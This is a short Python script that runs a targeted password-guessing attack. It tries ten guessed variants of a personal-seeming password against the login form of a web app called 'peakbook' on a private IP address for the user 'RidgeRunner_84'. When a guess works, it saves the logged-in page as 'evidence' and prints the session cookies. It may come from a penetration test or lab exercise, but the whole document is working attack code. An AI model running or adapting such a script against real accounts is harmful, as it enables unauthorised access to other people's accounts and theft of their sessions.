import http.cookiejar
import urllib.request
import urllib.parse
from pathlib import Path

BASE = "http://10.128.153.203:8080"

CANDIDATES = [
    "cherrypie1984",
    "cherrypie2004",
    "cherrypie84",
    "cherrypie2026",
    "CherryPie1984",
    "Cherrypie1984",
    "cherrypie2003",
    "cherrypie1999",
    "cherrypie",
    "CherryPie2004",
]

for pw in CANDIDATES:
    cj = http.cookiejar.CookieJar()
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(cj))
    data = urllib.parse.urlencode({"login": "RidgeRunner_84", "password": pw}).encode()
    req = urllib.request.Request(f"{BASE}/peakbook/", data=data, method="POST")
    with opener.open(req, timeout=8) as resp:
        body = resp.read().decode("utf-8", "replace")
        ok = "Incorrect email/username or password" not in body
        print(f"pw={pw!r:18s} status={resp.status} url={resp.geturl()} cookies={len(cj)} success={ok}")
        if ok:
            Path("evidence/web/peakbook_logged_in.html").write_text(body)
            for c in cj:
                print("  COOKIE:", c.name, c.value)
            break
